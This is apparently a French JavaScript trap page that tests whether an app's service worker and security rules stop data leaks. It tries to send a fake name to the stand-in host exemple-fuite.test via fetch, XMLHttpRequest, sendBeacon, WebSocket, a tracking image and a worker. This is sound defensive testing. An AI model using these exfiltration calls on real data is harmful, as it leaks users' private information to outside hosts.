// Page piège : mêmes verrous que l'app ; tente d'envoyer un faux nom par tous les moyens.
const sortie = document.getElementById("sortie");
const res = {};
const essayer = async (nom, f) => { sortie.textContent = "essai : " + nom; try { await f(); res[nom] = "PASSÉ ?"; } catch (e) { res[nom] = "bloqué"; } };

(async () => {
  // Second verrou : le service worker de l'app doit contrôler cette page.
  if (!navigator.serviceWorker.controller) {
    await navigator.serviceWorker.register("../sw.js", { scope: "../" });
    await navigator.serviceWorker.ready;
    if (!sessionStorage.recharge) { sessionStorage.recharge = 1; location.reload(); return; }
  }
  res["service worker actif"] = navigator.serviceWorker.controller ? "oui" : "non";
  await essayer("page → autre site (fetch POST)", () => fetch("https://exemple-fuite.test/collecte", { method: "POST", body: "DUPONT Marie" }));
  await essayer("page → site de l'app (fetch POST)", () => fetch("/collecte", { method: "POST", body: "DUPONT Marie" }));
  await essayer("page → XMLHttpRequest", () => new Promise((ok, ko) => { const x = new XMLHttpRequest(); x.open("POST", "https://exemple-fuite.test/xhr"); x.onload = ok; x.onerror = ko; try { x.send("DUPONT"); } catch (e) { ko(e); } }));
  res["page → sendBeacon"] = navigator.sendBeacon("https://exemple-fuite.test/beacon", "DUPONT Marie") ? "accepté par le navigateur" : "bloqué";
  await essayer("page → WebSocket", () => new Promise((ok, ko) => { try { const w = new WebSocket("wss://exemple-fuite.test/ws"); w.onopen = ok; w.onerror = ko; } catch (e) { ko(e); } }));
  await essayer("page → image extérieure", () => new Promise((ok, ko) => { const i = new Image(); i.onload = ok; i.onerror = ko; i.src = "https://exemple-fuite.test/pixel.png?nom=DUPONT"; }));
  const travailleur = await new Promise((ok) => {
    const w = new Worker("sonde-worker.js");
    w.onmessage = (e) => ok(e.data);
    w.onerror = () => ok({ "travailleur": "n'a pas pu démarrer" });
  });
  Object.assign(res, travailleur);
  await new Promise((r) => setTimeout(r, 800));
  sortie.textContent = JSON.stringify(res, null, 1);
  document.body.dataset.fini = "1";
})();
